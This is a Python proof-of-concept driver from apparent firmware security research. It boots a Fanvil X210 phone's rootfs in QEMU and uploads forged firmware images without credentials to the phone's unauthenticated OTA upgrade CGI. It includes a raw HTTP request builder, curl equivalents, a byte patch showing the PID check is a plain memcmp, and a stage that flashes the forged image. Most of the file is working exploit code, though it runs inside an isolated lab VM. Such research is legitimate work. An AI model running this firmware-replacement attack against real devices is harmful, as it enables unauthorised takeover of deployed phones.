#!/usr/bin/env python3
"""Full-system PoC driver for Fanvil X210 (B10-16): unauthenticated OTA CGI + forged image.

The vendor rootfs is packed as an initramfs (same lab adaptations as the Codex pass:
tmpfs instead of the jffs2 data partitions and postdetect=1 so that the vendor script
etc/init.d/onephone_apps starts its own `httpd -h /webroot -p 8080`), booted with the
generic armmp kernel on qemu-system-arm virt. Only 127.0.0.1 ports are forwarded.

usage: python -I vm_poc.py --rootfs DIR --devices devices.json --modules DIR --vendor-z V.z
                       --forged-z F.z --out OUTDIR [--lab-extra FILE=NAME ...] [--guest-script CMD]
"""
import argparse
import difflib
import json
import os
import select
import shlex
import signal
import socket
import stat
import subprocess as sp
import sys
import time
from pathlib import Path

KERNEL = Path.home() / "datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp"
GUEST = "192.168.1.179"
LAB_INIT = b"""#!/bin/sh
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
echo "[LAB] ARM virt, firmware rootfs"
mount -t devtmpfs devtmpfs /dev
mkdir -p /dev/pts /dev/shm
exec </dev/console >/dev/console 2>&1
mount -t proc proc /proc
mount -t sysfs sysfs /sys
for m in virtio_mmio failover net_failover virtio_net; do insmod /lab/$m.ko; done
umount /sys
umount /proc
echo "[LAB] exec /sbin/init"
exec /sbin/init
"""


def log(*a):
    print(time.strftime("%H:%M:%S"), *a, flush=True)


def patch(name, data):
    """Lab-only edits of vendor init scripts (documented in the report)."""
    dst = data
    if name in ("etc/init.d/nvdata", "etc/init.d/userdata"):
        dst = b"".join(
            line.replace(b"mount -t jffs2 $mtdblock ", b"mount -t tmpfs tmpfs ")
            if line.lstrip().startswith(b"mount -t jffs2 ") else line
            for line in data.splitlines(keepends=True))
    if name == "etc/init.d/onephone_apps":
        src = b"count=`cat /var/run/postdetect`"
        assert src in data
        dst = dst.replace(src, b'echo "[LAB] simulate postdetect=1 for this run only"\n        echo 1 >/var/run/postdetect\n        ' + src)
    if dst != data:
        return dst, "".join(difflib.unified_diff(data.decode(errors="replace").splitlines(True),
                                                 dst.decode(errors="replace").splitlines(True),
                                                 "original/" + name, "lab/" + name))
    return dst, ""


def pack(root: Path, devices: dict, modules: Path, extra: dict, out: Path):
    newc = bytearray()
    ino = [1]

    def pad():
        newc.extend(b"\0" * (-len(newc) % 4))

    def add(name, bits, data=b"", maj=0, minr=0):
        name = os.fsencode(name) + b"\0"
        fields = [ino[0], bits, 0, 0, 1, 0, len(data), 0, 0, maj, minr, len(name), 0]
        ino[0] += 1
        newc.extend(b"070701" + b"".join(b"%08x" % v for v in fields) + name)
        pad()
        newc.extend(data)
        pad()

    diffs = []
    for p in sorted(root.rglob("*")):
        n = str(p.relative_to(root))
        st = p.lstat()
        if stat.S_ISREG(st.st_mode):
            payload, d = patch(n, p.read_bytes())
            diffs.append(d)
        elif stat.S_ISLNK(st.st_mode):
            payload = os.fsencode(os.readlink(p))
        elif stat.S_ISDIR(st.st_mode):
            payload = b""
        else:
            raise ValueError(n)
        add(n, st.st_mode, payload)
    for n, (m, ma, mi) in devices.items():
        add(n, int(m, 8), b"", ma, mi)
    add("lab", 0o40755)
    for mod in ("virtio_mmio", "failover", "net_failover", "virtio_net"):
        add("lab/" + mod + ".ko", 0o100644, (modules / (mod + ".ko")).read_bytes())
    add("lab-init", 0o100755, LAB_INIT)
    for name, path in extra.items():
        add(name, 0o100755 if os.access(path, os.X_OK) else 0o100644, Path(path).read_bytes())
    add("TRAILER!!!", 0)
    newc.extend(b"\0" * (-len(newc) % 512))
    out.write_bytes(newc)
    return "".join(diffs)


class Vm:
    def __init__(self, initrd: Path, out: Path, name: str):
        self.out = out
        self.buf = bytearray()
        self.diff = []
        socks = {}
        for gp in (80, 8080):
            s = socket.socket()
            s.bind(("127.0.0.1", 0))
            socks[gp] = s
        self.ports = {gp: s.getsockname()[1] for gp, s in socks.items()}
        for s in socks.values():
            s.close()
        net = ("user,id=n0,restrict=on,ipv6=off,net=192.168.1.0/24,host=192.168.1.1," +
               ",".join(f"hostfwd=tcp:127.0.0.1:{hp}-{GUEST}:{gp}" for gp, hp in self.ports.items()))
        self.cmd = ["qemu-system-arm", "-name", name, "-no-user-config", "-nodefaults", "-display", "none",
                    "-monitor", "none", "-serial", "stdio", "-no-reboot", "-accel", "tcg",
                    "-M", "virt,highmem=off", "-cpu", "cortex-a15", "-m", "512M", "-smp", "1",
                    "-kernel", str(KERNEL), "-initrd", str(initrd),
                    "-append", "console=ttyAMA0,115200 earlycon=pl011,mmio32,0x09000000 loglevel=7 rdinit=/lab-init panic=-1",
                    "-netdev", net, "-device", "virtio-net-device,netdev=n0,mac=52:54:00:10:16:01"]
        (out / "qemu.cmd").write_text(shlex.join(self.cmd) + "\n")
        (out / "ports.json").write_text(json.dumps(self.ports, indent=1) + "\n")

    def __enter__(self):
        self.console = (self.out / "console.log").open("wb", buffering=0)
        self.err = (self.out / "qemu.stderr").open("wb")
        self.inputs = (self.out / "serial.in").open("wb")
        self.vm = sp.Popen(self.cmd, stdin=sp.PIPE, stdout=sp.PIPE, stderr=self.err, bufsize=0)
        log("QEMU pid", self.vm.pid, "hostfwd", self.ports)
        return self

    def __exit__(self, *exc):
        try:
            if self.vm.poll() is None:
                self.vm.terminate()
                try:
                    self.vm.wait(5)
                except sp.TimeoutExpired:
                    self.vm.kill()
                    self.vm.wait()
            log("QEMU exit", self.vm.returncode)
            self.console.close()
            self.err.close()
            self.inputs.close()
        finally:
            left = sp.run(["pgrep", "-a", "qemu-system"], capture_output=True, text=True).stdout
            mine = [l for l in left.splitlines() if "B10-16-poc" in l]
            log("leftover QEMU processes of this job:", mine or "none")

    def recv(self, t, marker=None):
        until = time.monotonic() + t
        while time.monotonic() < until:
            if marker and marker in self.buf:
                return True
            r, _, _ = select.select([self.vm.stdout], [], [], max(0, until - time.monotonic()))
            if r:
                b = os.read(self.vm.stdout.fileno(), 65536)
                if not b:
                    return False
                self.buf.extend(b)
                self.console.write(b)
        return marker in self.buf if marker else False

    def send(self, line):
        assert len(line.encode()) < 180, line
        data = line.encode() + b"\n"
        self.inputs.write(data)
        self.inputs.flush()
        self.vm.stdin.write(data)

    def run(self, cmd, t=30):
        """Run one command on the serial console and return its output."""
        start = len(self.buf)
        self.send(cmd)
        mark = f"==RC_{start}=="
        self.send(f"echo {mark}$?")
        if not self.recv(t, mark.encode() + b"0\r"):
            return None
        out = bytes(self.buf[start:])
        end = out.find(("\r" + mark).encode())
        return out[:end if end >= 0 else len(out)].decode("latin1")


def req(port, method, path, body=b"", headers=None, t=240):
    """Raw HTTP/1.1 request through the host-forwarded port; returns the untouched response bytes."""
    hdrs = {"Host": f"{GUEST}:8080", "Connection": "close"}
    hdrs.update(headers or {})
    if method == "POST":
        hdrs["Content-Type"] = "multipart/form-data; boundary=----B1016PoC"
        hdrs["Content-Length"] = str(len(body))
    head = f"{method} {path} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in hdrs.items()) + "\r\n"
    s = socket.create_connection(("127.0.0.1", port), timeout=t)
    chunks = []
    try:
        s.sendall(head.encode() + body)
        while True:
            b = s.recv(65536)
            if not b:
                break
            chunks.append(b)
    except OSError as e:  # server closed early (e.g. httpd rejected the request)
        chunks.append(f"\n[lab: {type(e).__name__}: {e}]".encode())
    finally:
        s.close()
    return b"".join(chunks)


def multipart(image: bytes, boundary=b"----B1016PoC"):
    return (b"--" + boundary + b"\r\n"
            b'Content-Disposition: form-data; name="file"; filename="firmware.z"\r\n'
            b"Content-Type: application/octet-stream\r\n\r\n" + image + b"\r\n--" + boundary + b"--\r\n")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--rootfs", required=True)
    ap.add_argument("--devices", required=True)
    ap.add_argument("--modules", required=True)
    ap.add_argument("--vendor-z", required=True)
    ap.add_argument("--forged-z", required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--lab-extra", action="append", default=[], help="hostfile=guestname")
    ap.add_argument("--stage", default="1")
    ap.add_argument("--post-mode", default="upgrade", choices=["upgrade", "upgrade_and_reboot"])
    ap.add_argument("--quick", action="store_true", help="skip the stage-1 image probes")
    a = ap.parse_args()
    out = Path(a.out).resolve()
    out.mkdir(parents=True, exist_ok=True)
    extra = dict(x.split("=", 1) for x in a.lab_extra)
    extra = {k: v for v, k in extra.items()}
    initrd = out / "lab.cpio"
    diffs = pack(Path(a.rootfs), json.loads(Path(a.devices).read_text()), Path(a.modules), extra, initrd)
    (out / "lab.diff").write_text(diffs)
    log("initramfs", initrd.stat().st_size, "bytes")
    forged = Path(a.forged_z).read_bytes()
    vendor = Path(a.vendor_z).read_bytes()
    t0 = time.monotonic()
    with Vm(initrd, out, "B10-16-poc") as vm:
        if not vm.recv(150, b"Please press Enter to activate this console"):
            log("no console prompt")
            sys.exit(2)
        vm.send("")
        vm.recv(2)
        port = vm.ports[8080]
        ok = False
        for _ in range(120):
            try:
                raw = req(port, "GET", "/", t=4)
                if raw.startswith(b"HTTP/1.0 200"):
                    ok = True
                    break
            except OSError:
                pass
            vm.recv(1)
        log(f"vendor httpd answers after {time.monotonic() - t0:.1f}s: {ok}")
        if not ok:
            sys.exit(3)
        ns = vm.run("netstat -lntp 2>/dev/null | grep -v '^Active'; ps | grep -E 'httpd|XGUI|post' | grep -v grep", 20)
        (out / "guest_netstat_ps.txt").write_text(ns or "")
        log("guest:\n" + (ns or ""))
        cgi = "/cgi-bin/ota-upgrade-cgi"
        qs = f"page={a.post_mode}&action=submit"
        boundary = "multipart/form-data; boundary=----B1016PoC"

        def save(name, text, raw):
            (out / name).write_bytes(
                b"# request sent by vm_poc.py over the forwarded port (raw HTTP/1.1 socket)\n"
                b"# curl equivalent:\n" + text.encode() + b"\n\n" + raw.replace(b"\r\n", b"\n"))
            first, _, rest = raw.partition(b"\r\n\r\n")
            log(name, first.decode("latin1", "replace"), "|", repr(rest[:400]))

        def post(name, what, image, t=240, query=None):
            t1 = time.monotonic()
            raw = req(port, "POST", f"{cgi}?{query or qs}", multipart(image), t=t)
            log(f"{what}: upload+CGI {time.monotonic() - t1:.1f}s")
            save(name, f"$ curl -i -X POST -H '{boundary}' -F 'file=@{what}' "
                       f"'http://<phone>:8080{cgi}?{query or qs}'   # no credentials", raw)
            vm.recv(2)
            return raw

        # (1) the page that hosts the upload form is behind Basic auth ...
        save("01_get_html_upgrade_page.http", "$ curl -i http://<phone>:8080/html/upgrade.html   # no credentials",
             req(port, "GET", "/html/upgrade.html"))
        save("01b_get_html_top_page.http", "$ curl -i http://<phone>:8080/html/top.html        # no credentials",
             req(port, "GET", "/html/top.html"))
        # (2) ... but the CGI is not. (a) garbage body
        post("02_post_cgi_garbage.http", "garbage.bin", b"B10-16 this is not a firmware image\n" * 4)
        # With the vendor form's query string (page=upgrade&action=submit) the CGI takes the
        # OTA header at offset 0 of the file part, i.e. the "inner" file .z[0x60:].
        inner_vendor, inner_forged = vendor[0x60:], forged[0x60:]
        if not a.quick:
            # (3) the vendor's own image, unauthenticated (control run)
            post("03_post_cgi_vendor_inner_image.http", "vendor-inner.bin", inner_vendor)
            post("03b_post_cgi_vendor_z_packet.http", "vendor.z", vendor, query=qs + "&name=not_match")
            # (4) the forged image, unauthenticated
            post("04_post_cgi_forged_inner_image.http", "forged-inner.bin", inner_forged)
            post("04b_post_cgi_forged_z_packet.http", "forged.z", forged, query=qs + "&name=not_match")
            # (4c) same forged packet with the plain-text PID changed: PID check is a memcmp
            wrongpid = forged[:0x3C] + b"9999" + forged[0x40:]
            post("04c_post_cgi_forged_z_wrong_pid.http", "forged-wrongpid.z", wrongpid, query=qs + "&name=not_match")
        if a.stage == "2":
            r = vm.run("/lab/flash.sh", 150)
            (out / "guest_flash_setup.txt").write_text(r or "")
            log("flash.sh:\n" + (r or ""))
            post("05_post_cgi_forged_inner_image_fakeflash.http", "forged-inner.bin", inner_forged, t=1500)
            vm.recv(5)
            r = vm.run("/lab/verify.sh", 300)
            (out / "guest_verify.txt").write_text(r or "")
            log("verify.sh:\n" + (r or ""))
    log("done in %.1fs" % (time.monotonic() - t0))


if __name__ == "__main__":
    sys.exit(main())
